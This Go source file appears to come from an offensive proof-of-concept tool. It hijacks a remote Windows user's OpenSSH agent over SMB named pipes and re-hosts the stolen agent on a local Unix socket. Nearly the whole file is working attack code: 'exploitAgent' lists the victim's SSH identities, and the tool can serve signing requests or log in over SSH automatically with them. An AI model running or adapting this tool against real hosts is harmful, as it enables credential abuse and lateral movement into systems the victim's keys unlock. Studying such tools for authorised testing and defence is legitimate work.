package main

import (
	"context"
	"errors"
	"fmt"
	"io"
	"net"
	"os"
	"os/signal"
	"path/filepath"
	"sync"
	"syscall"

	smb "github.com/TheManticoreProject/Manticore/network/smb/smb_v20/client"
	"golang.org/x/crypto/ssh"
	"golang.org/x/crypto/ssh/agent"
)

func serveAgentWithSSH(ctx context.Context, listener *net.UnixListener, remote agent.Agent, debug bool, req request) error {
	runCtx, cancel := context.WithCancel(ctx)
	defer cancel()
	bridgeDone := make(chan error, 1)
	go func() {
		bridgeDone <- serveAgentBridge(runCtx, listener, remote, debug)
		cancel()
	}()
	err := automaticSSH(runCtx, req, remote)
	cancel()
	bridgeErr := <-bridgeDone
	if ctx.Err() != nil {
		return nil
	}
	if bridgeErr != nil {
		return fmt.Errorf("The SSH agent bridge stopped: %w", bridgeErr)
	}
	if err != nil {
		return fmt.Errorf("The SSH session failed: %w", err)
	}
	return nil
}

func listenAgentSocket(path string, pid uint32) (*net.UnixListener, string, func(), error) {
	directory := ""
	if path == "" {
		var err error
		directory, err = os.MkdirTemp("", "ssh-poc-")
		if err != nil {
			return nil, "", nil, err
		}
		name := fmt.Sprintf("agent-%d.sock", pid)
		if pid == 0 {
			name = "agent-combined.sock"
		}
		path = filepath.Join(directory, name)
	}
	removeDirectory := func() {
		if directory != "" {
			_ = os.Remove(directory)
		}
	}
	absolute, err := filepath.Abs(path)
	if err != nil {
		removeDirectory()
		return nil, "", nil, err
	}
	listener, err := net.ListenUnix("unix", &net.UnixAddr{Name: absolute, Net: "unix"})
	if err != nil {
		removeDirectory()
		return nil, "", nil, err
	}
	listener.SetUnlinkOnClose(true)
	cleanup := func() { _ = listener.Close(); removeDirectory() }
	if err := os.Chmod(absolute, 0600); err != nil {
		cleanup()
		return nil, "", nil, err
	}
	return listener, absolute, cleanup, nil
}

// Keep ordinary identity/signature operations, including RSA signature flags
// and agent extensions, without allowing local clients to alter the agent.
type signingAgent struct{ agent.ExtendedAgent }

var errAgentMutation = errors.New("this bridge only exposes agent identities and signing")

func (signingAgent) Add(agent.AddedKey) error   { return errAgentMutation }
func (signingAgent) Remove(ssh.PublicKey) error { return errAgentMutation }
func (signingAgent) RemoveAll() error           { return errAgentMutation }
func (signingAgent) Lock([]byte) error          { return errAgentMutation }
func (signingAgent) Unlock([]byte) error        { return errAgentMutation }

func serveAgentBridge(ctx context.Context, listener *net.UnixListener, remote agent.Agent, debug bool) error {
	ctx, cancel := context.WithCancel(ctx)
	var mu sync.Mutex
	clients := map[net.Conn]bool{}
	var workers sync.WaitGroup
	stopped := make(chan struct{})
	go func() {
		defer close(stopped)
		<-ctx.Done()
		_ = listener.Close()
		mu.Lock()
		defer mu.Unlock()
		for conn := range clients {
			_ = conn.Close()
		}
	}()
	defer func() { cancel(); <-stopped; workers.Wait() }()
	for {
		conn, err := listener.AcceptUnix()
		if err != nil {
			if ctx.Err() != nil {
				return nil
			}
			return err
		}
		mu.Lock()
		if ctx.Err() != nil {
			mu.Unlock()
			_ = conn.Close()
			return nil
		}
		clients[conn] = true
		workers.Add(1)
		mu.Unlock()
		go func() {
			defer workers.Done()
			defer func() {
				_ = conn.Close()
				mu.Lock()
				delete(clients, conn)
				mu.Unlock()
			}()
			if err := agent.ServeAgent(remote, conn); debug && ctx.Err() == nil && err != nil && !errors.Is(err, io.EOF) && !errors.Is(err, net.ErrClosed) {
				errorf("[-] Local agent client disconnected: %v\n", err)
			}
		}()
	}
}

func singleAgent(client *smb.Client, pid uint32) (agent.ExtendedAgent, []accessibleUser, func(), error) {
	client.ProcessID = pid
	handle, err := openAgent(client)
	if err != nil {
		return nil, nil, nil, fmt.Errorf("The OpenSSH agent named pipe could not be opened for PID %d: %w", pid, err)
	}
	cleanup := func() { _ = client.CloseFile(handle) }
	remote := agent.NewClient(&pipeStream{client: client, handle: handle})
	keys, err := remote.List()
	if err != nil {
		cleanup()
		return nil, nil, nil, fmt.Errorf("The agent identities for PID %d could not be read: %w", pid, err)
	}
	if len(keys) == 0 {
		cleanup()
		return nil, nil, nil, fmt.Errorf("PID %d has no agent identities", pid)
	}
	identities, err := agentIdentities(keys, pid)
	if err != nil {
		cleanup()
		return nil, nil, nil, fmt.Errorf("The agent public keys for PID %d could not be parsed: %w", pid, err)
	}
	return remote, uniqueFindings(identities), cleanup, nil
}

func exploitAgent(req request, debug bool, onReady func()) error {
	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()
	statusf("# Exploiting %s as %s targeting %s (%s)\n", displayHost(req.Host), displayIdentity(req.Domain+`\`+req.Username), plural(len(req.PIDs), "PID", "PIDs"), formatPIDs(req.PIDs))
	progress := func(stage string) {
		if debug {
			printProgress(stage)
		}
	}
	res := result{Host: displayHost(req.Host), Auth: req.Auth, Pipe: pipeName}
	client, err := connectAgentSession(req, &res, progress)
	if err != nil {
		res.Error = err.Error()
		return errors.New(analysisFailure(res))
	}
	defer closeAgentSession(client)
	var remote agent.ExtendedAgent
	var identities []accessibleUser
	if len(req.PIDs) > 1 {
		remote, identities, err = combinedAgent(ctx, req, client)
	} else {
		var closePipe func()
		remote, identities, closePipe, err = singleAgent(client, req.PID)
		if err == nil {
			defer closePipe()
		}
	}
	if err != nil {
		if ctx.Err() != nil {
			return nil
		}
		return err
	}
	if ctx.Err() != nil {
		return nil
	}
	socketPID := req.PID
	if len(req.PIDs) > 1 {
		socketPID = 0
	}
	listener, path, cleanup, err := listenAgentSocket(req.Socket, socketPID)
	if err != nil {
		return fmt.Errorf("The local Unix agent socket could not be created: %w", err)
	}
	defer cleanup()
	onReady()
	statusln(accessibleKeysSummary(req.Host, identities))
	if req.Auto != "" {
		statusf("[*] Auto mode specified, attempting to authenticate via SSH %s\n", shellQuote(req.Auto))
		return serveAgentWithSSH(ctx, listener, signingAgent{remote}, debug, req)
	}
	statusf("[*] Hosting SSH agent at (%s) targeting %s (%s) for the following keys:\n", path, plural(len(req.PIDs), "PID", "PIDs"), formatPIDs(req.PIDs))
	fmt.Print(formatKeyCatalogue(keyCatalogue(identities)))
	return serveAgentBridge(ctx, listener, signingAgent{remote}, debug)
}
